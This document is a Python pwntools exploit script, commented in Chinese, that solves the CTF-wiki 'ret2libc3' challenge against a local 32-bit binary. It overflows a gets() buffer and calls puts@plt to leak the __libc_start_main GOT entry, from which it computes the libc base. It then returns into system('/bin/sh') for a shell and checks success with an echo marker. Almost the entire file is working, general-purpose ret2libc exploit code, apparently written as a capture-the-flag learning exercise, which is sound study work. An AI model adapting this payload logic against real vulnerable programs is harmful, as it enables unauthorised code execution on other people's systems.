#!/usr/bin/env python3
"""阶段 5（ret2libc3）：泄漏 libc 地址，计算 system 与 "/bin/sh"。

题目来源：
    https://github.com/ctf-wiki/ctf-challenges/tree/master/pwn/linux/user-mode/stackoverflow/ret2libc/ret2libc3
    SHA-256: f3683777aae2eb2851f94abd00ebfb9def8eadaeac93fbafb06cbeb274003814

题目条件：
    - 32 位 i386，NX 开启、No PIE、无 canary；main 中有 gets。
    - 二进制中既没有 system() 代码路径，也没有 "/bin/sh"。
    - 有 puts@plt、gets@plt，以及 __libc_start_main 的 GOT 项。

两阶段：
    1. main ret -> puts@plt(GOT['__libc_start_main'])，返回地址是 _start；
       puts 输出该 GOT 中的运行时地址，用来计算 libc 基址。
    2. _start 重新运行 main；第二次溢出调用
       system("/bin/sh")，地址由 libc 基址 + 符号偏移得到。

实际 libc：
    默认通过 /proc/<pid>/maps（pwntools 的 process.libs()）读取进程真正加载
    的 libc.so.6 及其 base，并使用它的符号偏移。泄漏后会把计算出的 base
    与进程实际的 libc base 比对，不一致直接报错。题目附带的 target/libc.so
    是旧版 glibc 2.23，与本机实际加载的 glibc 2.35 不一致；只有用实际 libc
    计算才能得到正确的 system 和 "/bin/sh" 地址。需要时可用 --libc 指定一个
    与运行进程完全一致的 libc 文件。

本脚本只启动本地题目进程，不连接任何外部服务。
"""

from __future__ import annotations

import argparse
import sys
import time
from pathlib import Path

from pwn import ELF, context, p32, process, u32

CASE_DIR = Path(__file__).resolve().parent
DEFAULT_TARGET = CASE_DIR / "target" / "ret2libc3"

BUF_TO_SAVED_EBP = 0x6C
RET_OFFSET = BUF_TO_SAVED_EBP + 4  # 0x70
FAKE_RET = 0xDEADBEEF


def find_loaded_libc(io, override: Path | None) -> tuple[Path, int | None]:
    """返回 (libc 路径, 进程映射中的 libc base)。

    override 指定文件时仍读取进程实际 base，供后续做精确校验；
    如果读不到映射，base 为 None，由调用方按页对齐做兜底检查。
    """
    libs = None
    try:
        libs = io.libs()
    except Exception as exc:
        if override is None:
            raise RuntimeError(f"无法读取进程映射来定位 libc：{exc}") from exc

    if libs:
        candidates = [
            (Path(path).resolve(), base)
            for path, base in libs.items()
            if path.endswith("libc.so.6")
        ]
        if candidates:
            actual_path, actual_base = candidates[0]
            if override is not None:
                return override.resolve(), actual_base
            return actual_path, actual_base

    if override is not None:
        return override.resolve(), None
    raise RuntimeError("进程映射中没有找到 libc.so.6，请用 --libc 指定")


def build_payload1(puts_plt: int, start: int, got: int) -> bytes:
    """phase 1：puts(GOT['__libc_start_main'])，然后回到 _start。"""
    return b"A" * RET_OFFSET + p32(puts_plt) + p32(start) + p32(got)


def build_payload2(system: int, binsh: int) -> bytes:
    """phase 2：system("/bin/sh")。"""
    return b"A" * RET_OFFSET + p32(system) + p32(FAKE_RET) + p32(binsh)


def wait_for(io, needle: bytes, timeout: float, what: str) -> bool:
    try:
        data = io.recvuntil(needle, timeout=timeout)
    except EOFError:
        print(f"[!] 进程在等待{what}时意外结束（EOF）", file=sys.stderr)
        return False
    except Exception as exc:
        print(f"[!] 等待{what}时出错：{exc}", file=sys.stderr)
        return False
    if needle not in data:
        print(f"[!] 等待{what}超时（{timeout}s）", file=sys.stderr)
        return False
    return True


def run_check(io, timeout: float, delay: float) -> bool:
    marker = b"STAGE5_LIBC3_OK_42"
    time.sleep(delay)  # 等 gets 消费 payload2、system 进入 shell
    try:
        io.sendline(b"echo STAGE5_LIBC3_OK_$((40 + 2))")
    except (EOFError, OSError) as exc:
        print(f"[!] 发送验证命令失败（进程可能已退出）：{exc}", file=sys.stderr)
        return False
    except Exception as exc:
        print(f"[!] 发送验证命令时出错：{exc}", file=sys.stderr)
        return False
    try:
        out = io.recvuntil(marker, timeout=timeout)
    except EOFError:
        print("[!] shell 在返回标记前结束（EOF）", file=sys.stderr)
        return False
    except Exception as exc:
        print(f"[!] 读取 shell 输出时出错：{exc}", file=sys.stderr)
        return False
    if marker not in out:
        print(f"[!] 未在 {timeout}s 内看到 {marker.decode()}", file=sys.stderr)
        return False
    try:
        io.sendline(b"exit")
    except Exception:
        pass
    return True


def main() -> int:
    parser = argparse.ArgumentParser(description="ret2libc3 本地复现（阶段 5）")
    parser.add_argument(
        "--target",
        type=Path,
        default=DEFAULT_TARGET,
        help=f"题目二进制路径（默认：{DEFAULT_TARGET}）",
    )
    parser.add_argument(
        "--libc",
        type=Path,
        default=None,
        help="指定 libc；脚本会用进程映射的 base 校验是否与实际加载一致",
    )
    parser.add_argument("--check", action="store_true", help="非交互验证")
    parser.add_argument("--timeout", type=float, default=5.0, help="接收超时秒数")
    parser.add_argument(
        "--delay", type=float, default=0.3, help="发送验证命令前的等待秒数"
    )
    args = parser.parse_args()

    target = args.target.resolve()
    if not target.is_file():
        print(f"[!] 未找到题目文件：{target}", file=sys.stderr)
        print("[!] 请按 analysis.md 获取并校验题目。", file=sys.stderr)
        return 2

    try:
        context.binary = ELF(str(target), checksec=False)
    except Exception as exc:
        print(f"[!] 无法解析题目 ELF：{exc}", file=sys.stderr)
        return 2
    context.log_level = "info"
    if context.binary.arch != "i386":
        print(f"[!] 预期 i386，实际为 {context.binary.arch}", file=sys.stderr)
        return 2

    puts_plt = context.binary.plt["puts"]
    got_libc_start_main = context.binary.got["__libc_start_main"]
    start = context.binary.symbols["_start"]
    print(
        f"[*] puts@plt={puts_plt:#x}, "
        f"GOT[__libc_start_main]={got_libc_start_main:#x}, _start={start:#x}"
    )

    try:
        io = process([str(target)])
    except Exception as exc:
        print(f"[!] 启动本地题目进程失败：{exc}", file=sys.stderr)
        return 1

    try:
        # 先等到第一次提示，确保动态加载器已经完成 libc 映射，再读 /proc maps。
        if not wait_for(io, b"Can you find it !?", args.timeout, "第一次题目提示"):
            return 1

        try:
            libc_path, actual_libc_base = find_loaded_libc(io, args.libc)
            libc = ELF(str(libc_path), checksec=False)
        except Exception as exc:
            print(f"[!] 定位/解析 libc 失败：{exc}", file=sys.stderr)
            return 1

        if libc.arch != "i386":
            print(f"[!] libc 架构不是 i386：{libc.arch}", file=sys.stderr)
            return 1

        try:
            off_libc_start = libc.symbols["__libc_start_main"]
            off_system = libc.symbols["system"]
            off_binsh = next(libc.search(b"/bin/sh"))
        except Exception as exc:
            print(f"[!] libc 中缺少所需符号/字符串：{exc}", file=sys.stderr)
            return 1

        print(f"[*] 实际 libc：{libc_path}")
        if actual_libc_base is not None:
            print(f"[*] 进程映射中的 libc base：{actual_libc_base:#x}")
        print(
            f"[*] 偏移：__libc_start_main={off_libc_start:#x}, "
            f"system={off_system:#x}, /bin/sh={off_binsh:#x}"
        )

        # --- phase 1: leak ---
        try:
            io.sendline(build_payload1(puts_plt, start, got_libc_start_main))
        except (EOFError, OSError) as exc:
            print(f"[!] 发送 phase 1 payload 失败：{exc}", file=sys.stderr)
            return 1

        try:
            leak_bytes = io.recvn(4, timeout=args.timeout)
        except EOFError:
            print("[!] 读取泄漏地址时进程结束（EOF）", file=sys.stderr)
            return 1
        except Exception as exc:
            print(f"[!] 读取泄漏地址时出错：{exc}", file=sys.stderr)
            return 1
        if len(leak_bytes) != 4:
            print(f"[!] 泄漏地址不完整：{leak_bytes!r}", file=sys.stderr)
            return 1

        leaked = u32(leak_bytes)
        libc_base = leaked - off_libc_start

        print(f"[*] 泄漏 __libc_start_main = {leaked:#x}")
        if actual_libc_base is not None:
            if libc_base != actual_libc_base:
                print(
                    f"[!] 计算的 libc base {libc_base:#x} 与进程实际 "
                    f"{actual_libc_base:#x} 不一致；--libc 与运行进程的 libc 不同",
                    file=sys.stderr,
                )
                return 1
        elif libc_base & 0xFFF:
            print(
                "[!] libc base 不是页对齐，--libc 可能与实际加载的 libc 不一致",
                file=sys.stderr,
            )
            return 1

        system_addr = libc_base + off_system
        binsh_addr = libc_base + off_binsh
        print(f"[*] libc base = {libc_base:#x}")
        print(f"[*] system = {system_addr:#x}, /bin/sh = {binsh_addr:#x}")

        # --- phase 2: system("/bin/sh") ---
        if not wait_for(io, b"Can you find it !?", args.timeout, "第二次题目提示"):
            return 1
        try:
            io.sendline(build_payload2(system_addr, binsh_addr))
        except (EOFError, OSError) as exc:
            print(f"[!] 发送 phase 2 payload 失败：{exc}", file=sys.stderr)
            return 1

        if args.check:
            if run_check(io, args.timeout, args.delay):
                print("[+] 验证通过：system('/bin/sh') 执行了 echo STAGE5_LIBC3_OK_42")
                return 0
            print("[!] 验证失败：未确认 system('/bin/sh') 成功", file=sys.stderr)
            return 1

        io.interactive()
        return 0
    finally:
        io.close()


if __name__ == "__main__":
    raise SystemExit(main())
